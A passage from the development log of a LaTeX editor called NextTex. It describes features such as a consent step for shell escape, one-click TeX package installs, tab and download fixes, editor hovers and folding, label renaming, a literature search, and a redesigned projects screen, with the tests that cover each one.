permission to run its own code is the same hole with an extra step,
applies with more force here. So the project asks, with `shell_escape =
true` in `nexttex.toml`, and this machine answers, once per project,
and the flag is passed only when both hold.

While the question stands the status strip says *shell escape?* beside
the build's state and becomes clickable even when the build has no
findings, because the drawer is where the question is drawn and the
drawer opens only from the strip; a project whose document builds clean
without the flag would otherwise ask somewhere nobody could reach. The
drawer's strip says what shell escape is, and *Allow* takes two presses
in the pip card's shape: the first changes to *Yes, allow it on this
computer* and says that every build of this project here may run any
program the document names until it is revoked; the second answers.
The settings sheet shows a *Shell escape* row only when the project
asks, never as a switch on every project, with the same two-press
*Allow* while the question stands and a one-press *Revoke* once it is
answered. The drawer explains minted's own error, *This package needs
shell escape*, as a permission rather than an edit.

A build without the flag under a document that names a program logs
`runsystem(...)...disabled (restricted)`, and the first build after
Allow used to log the same, because latexmk had decided nothing changed
and run no engine; that build is forced now. `nexttex.toml` saved in the
editor is also read at once, which it was not: the file was read when
the project opened and never again.

`tests/test_shell_escape.py` holds the four combinations of request and
answer, the forced rerun surviving a cancelled build, and the config's
validation; `tests/api/test_shell_escape_route.py` runs the whole path
with a real engine and a `\write18` marker file, and the re-read of a
saved toml; `e2e/specs/engine.spec.ts` answers the question from the
strip and the drawer in two presses, finds the marker appear, and
revokes from the sheet.

### A missing package is installed from its row

The commonest build failure on a TinyTeX is a `.sty` that is not there,
and the drawer's row for it said "run `tlmgr install <name>`", the one
instruction in NextTex that sent somebody to a terminal. The row now
carries the button. Opening the row asks the server which package
provides the file, from tlmgr's own file search, so the button says
*Install algorithm2e* before anything is pressed; a file no package on
the mirror provides says so and suggests the spelling, and a TeX with no
package manager leaves the row as it was. Two presses, the pip card's
shape: the first becomes *Yes, install algorithm2e* and says that it
downloads from a CTAN mirror with tlmgr and builds again; the second
installs, and the row then says the package is installed and a build is
under way. A failing install shows tlmgr's own words under the row in a
scrolling block, because a TinyTeX behind its mirror fails with "remote
repository is newer than local" and that sentence is the whole of the
fix. A missing `.cls` gets the same row under its own title.

Since 13 November 2026 the button stands in the Start here card when
the first error is the missing package, under the "What to do" that
names it, because the card said "the Install button here" while the
button sat inside a row that had to be opened first; the row Start here
is about carries none of its own, so there is never a second. When the
TeX has no package manager the card and the row say so in a quiet line
instead of promising a button that is not there.

`tests/test_texpkg.py` parses tlmgr's real output, remembers an answer
per file, refuses anything that is not a package name before the manager
sees it, and hands back the manager's words on failure;
`tests/api/test_tex_install.py` drives both routes through the stand-in;
`e2e/specs/tex-install.spec.ts` builds a document that asks for a package
nothing has, presses the button twice, reads the argv the stand-in saw
and finds a build follow, then shows the stale-mirror failure.

### A tab that is not in front still follows its file

Found while chasing a report that a deleted file's tab broke the other
tabs (the next section): the breakage had nothing to do with deletion.
A file open in a tab that was not in front did not take changes made
to it while it was parked, by an outside rewrite, by the agent or by a
collaborator; the tab came back showing what it showed when it was
parked, and the next remote change was then spliced into the wrong
offsets, "hTWe" in the middle of "here". The collaboration binding
watches the shared text only while its state is in the view. The parked
state is now brought into step with the shared text as it comes back,
with the caret moving as it would for an edit made in front, and the
History panel's comparison and the word count read a parked file's
shared text rather than its state. `frontend/src/panes/parked.test.ts`
holds the minimal change; `e2e/specs/parked-tab.spec.ts` rewrites a
parked file from outside and through the file route, brings the tab
back, and finds it current and still in step for the next change.

### A deleted file's tab closes, and closing the tab in front shows the next

The writer's report, raised mid-run: deleting a file that was open in a
tab left a dead tab on the strip, and while it was there the other
files did not display properly; closing the dead tab by hand restored
things. Three faults, not one.

The dead tab: a rename publishes `renamed` and the tab moves, and a
deletion published nothing that said a path had gone, so the tab stayed,
bound to a document the manifest had trashed. The delete route and the
watcher's deletion say `gone` now, and the tabs at or under a gone path
close, a folder taking every tab under it; the window that did the
deleting closes them at once rather than on the event.

The display: closing the tab in front, by any means, moved the strip to
the next tab and left the view on the closed file's text. `get()` hands
back the store's live state, and the close compared the new active path
against that state after writing it, so it never saw a change and never
opened the tab it had just put in front. It reads the old value first
now. This was the whole of "the editor goes crazy": the strip said one
file and the view showed another, bound to nothing.

And the parked tab of the previous section, which is why a file
rewritten from a shell kept showing its old text.

`tests/api/test_files.py` asserts `gone` on the route's event and on the
watcher's; `frontend/src/tabs.test.ts` holds the tabs a deletion takes;
`e2e/specs/deleted-open-file.spec.ts` deletes an open file from the
tree and from disk and a folder with two open files, and finds the tabs
gone and the one that is left in front, showing its file and writing;
`e2e/specs/tab-menu.spec.ts` closes the tab in front from the strip and
finds the next one shown.

### The TeX version on every build

The raw log a row opens begins with the engine's own version line,
"pdfTeX 3.141592653-2.6-1.40.29 (TeX Live 2026)", from the build that
wrote the log, and the bug report's tools table prints the same line
for TeX, which it had printed for git, Python, uv and Node and never
for the one tool a report about a build is about. `tests/test_compile_engines.py`
asks for the version once per process; `nexttex/install/survey.py`
fills the finding; `tests/api/test_report_route.py` finds it in the
report; `e2e/specs/tex-install.spec.ts` opens the raw log and reads the
first line.

## 41. The first roadmap run: the editor

The roadmap's second push: what the source pane can say and do.

### Hover says the number

Hovering `\ref{fig:a}` said "chapters/two.tex, line 4", which is where
the label is, not what the reference will say. Every build writes the
number into the `.aux` files, so the tooltip now says "Figure 3, on page
7" from the last build, with the file and line beneath it in the quieter
hint style, and the Ctrl-click still goes there. The kind is the word
hyperref's anchor names, Figure, Table, Equation, Section, Chapter,
Theorem and the rest; a kind nothing here names shows its number alone,
and a document without hyperref has a number and a page and no kind.
Before the first build there is only the place, as before. The
completion list inside a `\ref` shows the same words beside each label
in place of the file name once a build has given them. Since the frame
run (section 57, item 3.3) the card also draws the thing the reference
points at, a figure's picture, a table or an equation, with its
caption, and the place is `main.tex:88` in the mono.

Hovering `\includegraphics{figures/plot}` shows the figure itself, at
a size that stays a tooltip, above its resolved path, with the suffix
the call leaves off found among the images the symbol scan collected.
A PDF figure showed as the browser shows a PDF in an image tag, which is
not at all, and the path beneath still said which file it was. Since the
overhaul (item 3.6, 20 September) the hover is the card the Files drawer
opens beside a figure's row (§4), from the same thumbnail service: the
picture in a 3:2 box, a PDF's first page drawn by the pdf.js the preview
already loads, the path in the mono under it, and one line with the
pixel size (points for a page) and the size on disk, which the editor
reads from the tree's entry for the file along with the modification
time the thumbnail is cached under. The service is fetched when a figure
is first hovered, so the editor's chunk does not carry it. The fidelity
harness renders `image-hover` beside the page's image card.

`tests/test_auxlabels.py` parses fixtures copied from a real build,
follows an included chapter, refuses an input outside the build
directory and ends a loop; `tests/api/test_symbols_numbers.py` builds
for real and finds the numbers on the route; the vitests in
`latex-links.test.ts` and `latex-complete.test.ts` hold the wording;
`e2e/specs/latex-links.spec.ts` hovers a reference after a build and
reads "Section 1, on page 1", then hovers a figure and finds it drawn at
its own size.

### Sections and environments fold

A fold gutter beside the line numbers, on a LaTeX file only: a Python
script has no sections and gets no gutter, and the read-only version
view folds like the live one. A section folds to the line before the
next heading of its level or above, trailing blank lines left out so the
fold ends where the prose does, and the last one to `\end{document}`;
an environment folds to the line before its `\end`, which stays visible
so the fold reads as a closed box; a `\begin` and `\end` on one line, an
unmatched `\begin`, and the `document` environment fold nothing, and a
verbatim block is opaque, so an `\end{itemize}` quoted inside one closes
nothing. The ranges come from the text, not from a syntax tree, because
the LaTeX mode is a stream parser with no tree, and they are computed
once per document version since the gutter asks about every visible
line on every redraw. Folding is a view decoration: the shared document
and its undo history are untouched.

The marker is a chevron in the gutter's own ink, shown while the gutter
or its line is under the pointer and on every folded line, rather than a
column of arrows beside every section the rest of the time; the
placeholder says how many lines are hidden and unfolds on a click.
`Mod-Shift-[` folds the section or environment the caret is in, walking
up to the innermost range that reaches the caret, where the library's
own command folds only a range starting on the caret's line;
`Mod-Shift-]` unfolds, and `Mod-Alt-[` and `]` fold and unfold
everything. The gutter and the fold service cost 8.3 kB of the entry
chunk, which took it over its budget; rather than raise the budget a
third time, the rail's four footer panels, the trash, the papers, the
context and git, are fetched when the editor opens rather than shipped
with it, as `bench/thresholds.json` had asked for before the next
raise, and the chunk is 21 kB smaller than before the gutter.

`frontend/src/folds.test.ts` holds the ranges: nesting, the last
section, a starred heading, a commented one, an environment inside a
section, the opaque verbatim block, and the cases that fold nothing;
`e2e/specs/folds.spec.ts` folds a section from the gutter, reads the
placeholder's count, finds the section below still shown, unfolds from
the placeholder, folds a list on its own, and folds and unfolds by
keyboard from inside a section.

### A bar above the source says where you are

A long chapter says which section the top of the pane is in without
scrolling up to find out: a one-line bar over the source, in the quiet
ink, with the trail from the outermost enclosing heading down to the
current one, "Method › Sampling › Frames", the last of them a shade
darker. It is driven by the first line on screen, read off the editor's
own line blocks on scroll once a frame, and not by the caret, which is
the question the Sections panel already answers and a different one:
the caret can be forty lines below the top of the screen, in the next
section. The bar hides before the first heading, on a heading's own
line, where the source already says it and a bar would cover the line
beneath, in a file with no headings, and while an old version is on
screen, whose lines are not the outline's. A click goes to the heading.
An `\include` in a skeleton is not a place a reader is inside, and the
bar names the last real heading above it instead.

`frontend/src/section-at-top.test.ts` holds the hide rules and the
trail; `e2e/specs/sections.spec.ts` scrolls a long chapter into its
second section, reads the bar, clicks it to the heading, and scrolls to
the top to find it gone.

### Rename a label or citation key everywhere

Renaming `fig:overview` was a project-wide replace the writer had to
scope by hand, and a replace does not know the syntax: `fig:a` matches
inside `fig:ab`, and a name in a comment is rewritten as readily as one
in a `\ref`. The hover on a `\label`, a `\ref` or a `\cite` now carries
two verbs, *Find references* and *Rename*, and F2 on one is the rename.
Both go to the search panel, which opens the way Mod-Shift-F opens it:
it lists every use file by file, "4 uses of sec:a in 2 files, 1 in a
comment", with a `%` beside a use that sits in a comment, and *Rename*
puts a box under the summary with the name filled in and selected. A
new name and Enter ask first, in the sentence the project replace uses,
because it is the same edit, across the project and not one Mod-Z can
take back; *Rename everywhere* writes it, each changed file keeps a
version, and the editor shows the new name at once since the save went
through the shared document. A hit in a comment is left alone unless
the checkbox that appears when there is one is ticked. A label is found
in its definition and in the whole reference family with comma lists; a
citation key in the `.bib` entry's own line and in every cite command
with its optional arguments; a macro at its definition and at every use
that is not the head of a longer name. `fig:a` leaves `fig:ab` alone,
and `knuth` leaves `knuthx` alone. Typing a query or pressing Close or
Escape leaves the references and the panel is a search again.

`tests/test_rename.py` holds the syntax, the prefix cases, the comment
and the regex characters; `tests/api/test_rename_routes.py` renames
across two files and the bibliography and finds a version for each;
`e2e/specs/rename.spec.ts` renames from the tooltip with the
confirmation, reads both files and the histories, and opens the rename
by F2 and the list by the other verb.

## 42. The first roadmap run: papers, provider and window

The roadmap's third push.

### Search the literature yourself

The agent can search Crossref, OpenAlex and Semantic Scholar and the
writer without an agent could not, which is the one place the README's
promise that everything the agent does with references is yours without
one did not hold. The Papers section at the foot of the file list has a
search box above its DOI box now: a query, a chooser for the publisher,
Enter or *Search*, and each result as a row with its title, its first
author with "et al." when there are more, its year and its venue, and an
*Add* that goes through the same add-by-DOI path as the box beneath, so
what lands in the `.bib` is the publisher's own record either way; the
row then shows the key it made, or the reason it could not. A record
with no DOI says so in place of the button. The route asks the vendored
search on a worker thread, ten rows, and a publisher that will not
answer is a 502 with its words rather than a 500. The box is there
whenever the project has a `.bib`, since that is where an *Add* would
go.

`tests/api/test_library_routes.py` stubs the publisher and holds the
row shape, the refusals and the 502; `e2e/specs/papers.spec.ts`
intercepts both routes, searches from the box, reads the rows, adds one
and finds its key beside it.

### Local models through the OpenAI provider

The OpenAI provider spoke to one host. Ollama, LM Studio, vLLM and most
local servers speak the same protocol, so the sign-in form's OpenAI
panel gains a *Base URL* field under the key and the model, with a
sentence that names the two common ones, `http://localhost:11434/v1`
and `http://localhost:1234/v1`, and says that with one no key is needed
and nothing leaves this machine. The key is optional once a URL is
typed; the model becomes required, and the form says so before it saves
rather than letting the first turn fail, because a local server has no
default model the way OpenAI does; an empty URL is OpenAI itself. The
status route answers ready on a URL alone and carries the URL, and
choosing no agent forgets it with the key. The README's sentence that
nothing leaves the machine now holds with an agent running, and its
list of what goes out says so.

*(Historical note: the direct OpenAI provider was subsequently retired in
favour of custom API key + base URL support directly inside the CLI harnesses,
tested in `tests/api/test_agent_opted_out.py` and `tests/texbang/test_harness_adapters_and_api.py`.)*

### The page in its own window

A writer with a second monitor wants the typeset page on it, alone and
live, and the only way to get it was a second copy of the whole app,
with its rail and its editor and its own idea of which tab is in front.
The preview tab's menu gains *Open in its own window*, under *Download
PDF*, which opens the same document at `?page=<project>&document=<name>`
in a new window. That window holds a one-line header, the logo, the
project's name and the document's, and the page beneath it and nothing
else: the PDF pane with its own zoom, its own view mode and its own
find, the `nexttex.pdf.*` preferences shared with the main window
because a second monitor wants the same page at the same size. It sits
on the same event stream, so a build in the first window redraws it,
and it asks for a build when it opens so it never shows the absence of
one. A double-click on its page has no editor to go to and does nothing.
The browser decides whether the new window is a window or a tab, and
the writer can drag it either way.

`frontend/src/page-window.test.ts` reads the URL back and refuses an id
that is not one and a document that tries to leave the project;
`e2e/specs/page-window.spec.ts` opens the window from the menu, finds the
page and no editor or tree in it, grows the document in the first window
and watches the page count change in the second.

## 43. The history panel reviewed, and a Markdown preview that behaves like the page

Two requests from the writer in September 2026, after the first roadmap
run: a look at the history panel, whose close arrow was drawn over other
things, and a Markdown preview whose tab brings its file and whose page
can be double-clicked to reach the line. Each subsection says what
changed, why it is shaped that way, and the tests that hold it.

### The header held five things in 264 pixels

The panel's one 32 px header carried the title, the *This file / Whole
project* toggle, the file's name, the size the history holds on disk and
the close chevron, and everything but the name was `shrink-0`. About 300
px of it in a 264 px panel: the name was squeezed to nothing, and the
chevron, the one thing in the row that must not lose, was drawn over the
size and squeezed to 18 px. The header is two rows now. The first is the
handle, the title, the file's name with its full path as a title, and
the chevron, and it closes on a click as it did. The second is a toolbar,
the toggle at the left and the size at the right, and does not close on a
click because a toolbar is a different kind of thing from a handle.
`e2e/specs/history-panel.spec.ts` measures the chevron's box against the
toggle's and the size's, docked and over the editor, and finds the name
drawn at a width.

Reading the file to fix that found four more things, each of which had
been true since the panel was built. **A row could not show that it was
hovered or chosen**: both were drawn in `--surface-2`, which is the
panel's own ground, so the 2 px pen bar was the whole of the selection
and hover was nothing at all. Rows paint `--surface` now, one step off
the panel's ground, which is the file tree's own rule on its own ground.
**Name it and Compare were hover-only**, so a finger on a tablet and a
keyboard on any machine could see a version and do nothing with it; the
row that has been chosen carries them without a pointer over it, and so
does a row with focus inside it, and the size gives way to them on the
same terms. `touch.spec.ts` taps a row and finds the control. **Escape
did nothing in the panel** unless a version was on screen, though §19
had claimed the panel owned the key; and the shell's own Escape stood
down whenever the panel was open, on the premise that it covered the
screen, which a docked panel does not, so a writer in the composer with
history open could not close the chat. The keyboard arrives with the
panel now, so Tab and Escape work from the moment it opens; Escape
leaves one level at a time, the way it does on the agent screen, a
version being viewed going back to now first and the next press closing
the panel; cancelling a name with Escape cancels the name and nothing
else; and the shell no longer stands down for it. **A truncated reason,
name or path** carries its full text as a title.

**The viewing banner tore its buttons in a narrow pane.** It was a fixed
26 px with nothing said about wrapping, and beside a docked history panel
the editor is narrow enough that "Show what's gone" broke across two
lines with the second drawn outside the bar. It wraps now, and each
control keeps its rule with it so a second row starts with a word rather
than a stray line; the spec measures every button whole inside the
banner at 1100 px.

### The list follows the versions as they are recorded

The panel read its list when it opened and again after every build,
which is the right trigger for a `.tex` and the wrong one for everything
else: a `.md` typed into never builds, so its versions were recorded and
the open panel went on showing the list from when it opened, and a
collaborator's version arriving through history sync waited for the next
build the same way. The server says `history_changed` now, from the
history's own hook, the one the peers already listen on, naming every
file whose log grew a moment after the last of them; the panel refreshes
the file's list when the file on screen is named, and the size and the
project timeline on any. The mechanics are in `docs/architecture.md`.
`e2e/specs/history-panel.spec.ts` opens the panel on a `.md`, types, and
finds a new row while the event counter shows that no build ran.

### The Markdown tab brings its file

A document tab on the preview strip has always brought its file to the
source pane, through `showPreview`; the Markdown tab brought its
rendering forward and left the editor on whatever it had, so reading the
notes and then wanting to write in them meant a second click in the
tree. The rendering and the source are one file, and choosing to read it
is choosing to be in it, so the tab opens its file now, on the strip's
own terms: nothing moves the keyboard. The script tab deliberately does
not: its content is a run's output, read beside the page while the
chapter that includes the figure is being written, and pulling the
source to the script would take the writer away from what they were
doing. `e2e/specs/markdown-preview.spec.ts` puts `main.tex` in front,
chooses the Markdown tab, and finds `notes.md` the source tab in front.

### A double-click on the rendering goes to its line

The page has had this since §6, through SyncTeX and a round trip to the
server, and it is the thing that makes a preview beside the source worth
more than one in another window. The Markdown pane needs no server for
it: the parser read the file's lines itself, so every block carries the
line it starts on and every list item its own, in `data-line`, and a
double-click on the rendering names the line. Which line of a paragraph
that spans several is answered by the word the second click selected,
looked for on the block's own lines; the editor then selects that word
with the same `locateWord` the page's jump uses (§112), told the
source is plain prose so a `%` on the line is a percent sign and not a
comment, the case that would otherwise blank "users" out of "50% of
users". A code block's text is one line below its fence, and a click on
punctuation or a bullet lands at the block's first line.

The chat's comparison of two blocks still ignores the lines on purpose,
since a message redrawn for a line inserted above would redraw every
block below it for no visible change; the pane compares them as well,
because it writes them into the DOM and a paragraph that moved down has
to be drawn again or its double-click would name the old line.
`prose-lines.test.ts` holds the line of every kind, of each list item,
of a fence, and under Windows line endings and runs of blanks;
`markdown-source.test.ts` holds the word's line inside a block and the
comparison; `locate-word.test.ts` holds the plain case both ways; and
the browser spec double-clicks the bold word and finds it selected, its
end at exactly its line and column.

### The whole project downloads from inside it

Reported by the writer during this run: *Whole project* from the
download menu inside an open project failed with the browser's "Check
internet connection", while the same download from the project list
worked. Both screens asked the same route through the same `<a
download>` link, the route is unchanged since the install that saw it,
and the server's journal held no error. Driving a real Chromium against
the running install reproduced it exactly: over the tailnet's HTTPS
address, from inside an open project, once the page had been open about
ten seconds, the browser cancelled the link download before sending a
byte; within eight seconds it went through, over plain HTTP it never
failed, and a `fetch` of the same URL from the same page at the same
moment succeeded every time. What Chrome's download manager objects to
in that state was not established, and it is recorded as such rather
than guessed at; what is established is which road works. The ZIP takes
it now: fetched by the page and saved, the way the PDF download has
been since it needed to say why a document did not typeset, from all
three places the ZIP is offered. And since nothing in what was seen was
about the ZIP's URL, the same probe was pointed at a single file and at
a PDF by the link road, and both were cancelled the same way, so the
writer had five more broken controls on that install: the tree's
*Download*, the source tab's, the figure viewer's, and the history
panel's and the viewing banner's *Download* of a version. Every one of
them goes through `download` in `chrome.tsx` now, and the link helper is
gone so nothing can reach for it again. A 500 or a 503 becomes a
sentence in the corner rather than a file called `download`. On the way, the
archive's walk stopped taking an atomic write's scratch file and stopped
failing whole when a listed file is gone by the time it is read, which
an open project, written under the walk every 120 ms, can do.

`e2e/specs/download.spec.ts` downloads from inside the project while
typing and with a build running, twice, and reads the archive's own
directory back to find the sources and no build output; and from the
list. `tests/api/test_download.py` deletes a listed file under the walk
and finds the archive whole without it, and a scratch file never taken.

### The rendering follows the caret, gently

The last half of behaving like the page. §28 records how the page
follows the caret after a build: both the agent's edits and the writer's
own typing move it, and one rule keeps it quiet, the move happens only
when the target is not already in front of the reader. The rendering
has no build to wait for, so it follows on the text's own cadence: when
the text changes and this keyboard typed within the grace `timing.ts`
keeps, the block holding the caret's line is scrolled into view if it
is off screen, and left alone if it is not. The effect depends on the
text and never on the caret, which is what makes the anti-jump cases
hold: a click into the editor after reading the rendering changes no
text and moves nothing, and a collaborator's or the agent's change
arrives with nobody typing here and moves nothing. No flash, because
nothing was built. `e2e/specs/markdown-preview.spec.ts` types at the end
of an eighty-paragraph file and finds the last block in view, then
scrolls back to the top, clicks into the editor without typing, and
finds the pane where it was left.

### The file and its rendering close each other

Reported by the writer the day the Markdown half shipped: closing the
`.md` left its rendering on the preview strip, and closing the rendering
left the file open. §34 settled the rule for documents, a preview that
stops closes its files and a followed document leaves with its last
file, and §39 had given the Markdown tab the script tab's rule instead,
staying closed while the file is typed in. A run's output is a thing of
its own and can be read after its script is closed; a rendering is the
file and nothing else, so the two are one thing to close, in either
direction. Closing the file's tab takes the rendering with it, and
closing the rendering closes the file, both through `closeMany` in one
store write, so the file lands on the reopen stack and `Mod-Alt-Shift-T`
brings the pair back, the follow effect restoring the rendering as the
file returns. The script tab keeps its own rule. The spec closes each
side in turn and finds the other gone, and reopens the file to find
both back.

### The panel as the page draws it

*Revised in the visual overhaul, 19 September 2026.* The panel is drawn as
the direction page draws the History drawer: on `--surface-2` with no rule at
its edge; a heading row with the title, the file in the third ink and the
close control as the kit's icon button; a 32 px toolbar with the This file
and Whole project switch as the kit's Segmented on a drawer's tone (the tray
on `--surface`, the chosen segment on the wash) and the kept size beside it;
day headers in the third ink; rows at 13 on 18 with the time in the third
ink, who in the first (the pen for Claude), the size at the right giving way
to Compare and Name it under the pointer, and the reason or the name as a
second line in the third ink; the chosen row and the hovered row on the wash,
with no pen bar. The panel keeps its dock beside the editor until the
activity bar lands and it becomes a drawer like the rest.

## 44. The projects screen is a rail beside the list

The writer asked for a revamp with one complaint and two requests: with a
long list, starting something, joining something, the settings and the
update were all out of reach, and the list wanted a search box and a way
to sort it. Five layouts were drawn as a page they could try, each with
the list as the only thing that scrolls and everything else pinned
around it, and they chose the rail.

### The rail, the list, the footer

Everything on the screen that is not a project stands in a 280px column
on the left: the brand and its strapline, the writing agent, the three
ways in as a stacked group where the chosen one unfolds its fields in
place (revised below: they are a row of tiles now, with the form under
them), and at the foot, help and the cog. The update and the password
nudge are a footer under that column. The list has a header with the
heading and count, the search box, the sort and Back, and the rows
scroll under it. Nothing else moves. `e2e/specs/projects-list.spec.ts`
seeds thirty projects, scrolls the list to its end, and finds the brand,
Start something new, Join, the search, the sort and the cog all still in
the window, with the screen's own scroll height equal to its client
height.

Placement is by grid area rather than by document order, and the order
is chosen for the screen's readers: rail, then list, then footer. The
footer's nudge says "your projects", and nineteen browser specs wait for
the first thing on the screen that says Projects, which has to be the
heading. The heading is drawn once the list has answered, so that wait
keeps the timing it had. The cog, the help button and the agent control
exist exactly once in the DOM; the phone layout below moves them with the
grid rather than drawing a second set.

Every pane is `--surface`. The proofing grey, `--surround`, is darker than
the three surfaces the inks were certified against, and the sheet had
been the one place small dim text sat on it, corrected by a rule that
stepped `--ink-3` up to `--ink-2` on that plane. The rail, the list and
the footer sit on a surface, the grey shows only as the seams between
them, and that rule went with the sheet. The axe pass in
`e2e/specs/a11y.spec.ts` over this screen is the check.

The rail is 280 and not narrower because the join invite box, the
template chooser, the offer card's outcome words and the update footer's
wrapped lines all need it. The update footer's lines wrap now, since a
message, a button and Report a problem on one line are wider than the
rail; nothing is carried off a line, it drops under. The spec that guarded
Try again against a long reason from git used to assert the row's height,
which wrapping makes false, and asserts its premise instead: the message
is one truncated line with the whole of it in its title, and both
controls are inside the footer's box.

The ways in scroll inside the rail on a window too short for them, and
the footer keeps to half the window, so a 260px-tall window, which
`e2e/specs/menus-on-screen.spec.ts` opens, still reaches the first row.
The help card, which used to be drawn absolutely under its button, is
placed by `placeMenu` from `frontend/src/place-menu.ts`, the file menu's
road: under the button when there is room, above it when there is none,
and pushed in from the edges, so at the foot of a rail it opens upward
and on a phone it stays on the screen.

An error that belongs to a row, a PDF that did not typeset or a remove
the server refused, is said above the rows rather than under the form in
the rail, where it read as an error about starting something. The form's
own error stays under the chosen way in and clears when another is
chosen. The join offer card is drawn after the third way in, so it sits
under Join whatever is chosen: a rejoin from a row produces an offer
while the chosen way in is still Start something new.

### The ways in are tiles

The writer's first sight of the rail turned up the one thing the
mockups had not shown with a form open: with Start something new
unfolded in place, Point at a folder and Join a shared project sat
under its Create button and read as its children, and a text label with
a rule on its left did not say "press me". Five variants were drawn as a
page they could try, cards, a segmented switch, an accordion, tiles, and
a button column with the form under it, and they chose the tiles. The
three ways in are one row of icon tiles, a plus, a folder and a link,
each with one word under it, the chosen one filled in the hint wash and
a closed one lifting its border and its word to the hint colour under
the pointer; the form for the chosen one is under the row, so it is
never between the three. The rules are plain CSS under `.nx-way-tile`,
because the chosen state travels as `aria-pressed` and a utility cannot
see it.

The word on the tile is short so three fit across the rail, and the
button's name is the whole phrase, through `aria-label`: a screen reader
hears "Start something new", every spec that finds the buttons by name
still does, and the visible word is contained in the name, which is
what label-in-name asks. The phone drawer needs nothing; the same row
sits across it. `e2e/specs/projects-form.spec.ts` finds the three on one
row, each under 90px wide, the chosen one pressed and the form below the
row's bottom whichever is chosen, and a hovered tile's border in the
hint colour.

### Search and sort

The search box is on the header whatever the count. The rule that
showed it at six projects, and the constant that carried the number, are
gone: a control that appears once the list is long is one nobody has
learned by the time they need it. `/` reaches it from anywhere on the
screen that is not a field.

The sort is a select with two choices, last opened and name. Last opened
is the order the server already answers in (two opened in the same
moment, which a seeded or hand-written registry can hold, come by name
and then by path since the backlog close-out, so the order is a function
of the entries alone), and `sortProjects` in
`frontend/src/project-filter.ts` hands that array back untouched, so
every row keeps its identity; name is a sorted copy through one
`Intl.Collator` with case folded, accents ignored and digits read as
numbers, so `chapter-3` sits before `chapter-10`, with the path as the tie
break. The rows carry when a project was last opened, which is what the
registry records; a sort by when it was last edited would need the server
to learn that first, and was not asked for. `visibleProjects` filters and
then sorts, and the arrow keys, Enter and Down from the search box all
walk that one list. The choice is kept per browser under
`nexttex.projects.sort`, through the same guarded `localStorage` helpers
the appearance settings use, now exported from `frontend/src/appearance.ts`
rather than copied; a stored value that is not a known key is the
default. The spec sorts by name, reloads and finds the order kept, and
walks the sorted rows with the arrows. (Since the backlog close-out every
per-browser choice goes through those two helpers or through
`remember.ts`: seven panes had carried a copy of the try/catch and two,
the git panel and the page pane, had none, the page pane reading its
mode and zoom bare inside `useState`, so a storage that throws, which a
private window or a blocked site does, took the pane down on mount.
`stored-guard.test.ts` reads the source and names any file that reaches
`localStorage` on its own.)

### A phone

Below 720 shell pixels, `BREAKPOINTS.phone` in `frontend/src/layout.ts`,
the rail is a strip along the top with the brand, a New button, help and
the cog, and the ways in are hidden until New opens them as a drawer from
the bottom of the screen, a dialog that `useDismiss` handles: focus goes
in, Tab wraps, Escape and a press outside close it and focus returns to
New. The breakpoint is judged from `viewportWidth()` and carried as a
`data-phone` attribute rather than as a media query, because the
interface size is a `zoom` on the root and a media query would judge the
window instead of the shell; the number is `MIN_SHELL`, the width at
which the editor stops claiming to be a layout, and the two are declared
equal on purpose. A rejoin on a phone opens the drawer when its offer
arrives, since a card arriving into a closed drawer would wait there
unseen; `e2e/specs/moved-project.spec.ts` plays a rejoin back at 390px
and finds the card in the open drawer.

### Browse

Asked for mid-run, in these words: a Browse button for "where", so the
folder is chosen visually rather than typed. A browser's own folder
dialog cannot serve, because what it hands back is files and never a
path on the server's disk, and the server's disk is the one that
matters. So the button opens a card that walks that disk, the papers
chooser's walk with a different footer. The walk itself, the path box,
the row that goes up and the folders under the one being looked at, is
`frontend/src/panes/FolderBrowser.tsx` now, taken out of
`PapersChooser.tsx` so the two have one copy; the chooser keeps its PDF
counts and its Read button around it, and asks `/api/browse` not to count
PDFs for the picker, since that opens every child of home.

What choosing means depends on the way in, and the footer says so.
Pointing at a folder means that folder, since it already holds the
project: "Use this folder". Starting something new or joining needs a
folder that does not exist yet, so the picked one is the parent and the
project's own folder goes under it: "Put it in here" fills the field with
the folder and a name made from the title, lower-cased and hyphenated,
and when there is no title yet, or the project is somebody else's and
has no title here, with the folder and a trailing slash, the field
focused and the caret at its end for the writer to finish. The
arithmetic is `projectFolderFor` in `frontend/src/project-path.ts`,
tested without a browser, as is `startingPoints`, which opens the walk
on what the field says when that is a folder, on its parent when it
names one not yet made, and on home otherwise.

The card is placed by `placeMenu` from the button, and measured again
when the listing lands: it is a heading and a footer until then, and a
placement made at that height put the folders below the bottom of a
phone once they arrived. Escape closes the card and only the card; on a
phone it stands inside the drawer, which is itself a dialog listening
on the window, so the card stops the key. `e2e/specs/projects-form.spec.ts`
browses into a seeded folder and creates a project under it, finds the
trailing slash and the caret with no title, opens an existing folder
through the picker, and on a phone finds the card inside the window and
the drawer still open after Escape.

The overhaul's front door (item 3.1, 20 September) made the list the
screen, as the direction page drew it on version 11 and the writer agreed.
The rail, the tagline, the tiles and the foot went. A 40 px app bar on the
second surface carries the mark, the name and the version at the left and,
at the right, the agent control and icon buttons for everything the foot
held: Check for updates, which is the one thing on the bar with a state of
its own, pen-coloured with a dot and a pulsing ring while an update is
waiting (the ring still, under reduced motion), its glyph pulsing while a
check or an update runs (the glyph, not the button: a control that shrinks
with its pulse moves under the pointer reaching for it, which is how the
first version timed a click out under load) and the warning colour when
the install needs a hand, and which opens the update sheet; Report a
problem, which opens the report as a sheet; the screen guide; and
Settings. Under it the head: "Projects" at the display size, the find field
with the search icon and the `/` hint (still reachable with `/`), one
filled "New project", and a quiet "Other ways in" menu whose three items
each carry a line saying what they do (Open a folder, one that already
holds a document; Join a shared project, paste the invite; Bring one from
elsewhere, a zip, an arXiv id or a git URL), a sheet on a phone. The list
header line is the sort as a small segmented control, Last opened and Name,
with the count at its right. A project is a card on the first surface,
8 px round, the name at 17 on 24 and 600 with a shared project's mark
beside it, the place under the name with home folded to `~`, and at the
right the time it was last opened at rest, giving way under the pointer to
Open, Share, Zip, PDF, Archive and Trash (§55); a missing folder says so in
the warning colour with "Find it" beside it, and its row keeps its actions
shown. The cards run the width the head runs, with the head's 40 px at
each side, so a hovered card's actions sit under New project rather than
stopping short of it (the 880 px cap the rail-and-list screen had put on
its rows outlived the rail by a push, and was found while the README's
picture of this screen was being taken). All four ways in open one sheet
with their own title, field and
copy: New project with Name, Where and Browse, and Start from as a
segmented control of the templates; the others with the invite, the source
and "Choose a zip", or the folder alone; the join offer draws inside the
join sheet. The update foot's states are the same states inside the update
sheet, with the same strings and testids; "Check for updates" is the
sheet's first line before any check was asked for. The password nudge is
the bar's lock (below, with the rest of 3.2). On a phone the
app bar keeps its icons, the agent control leaves it, the head wraps with
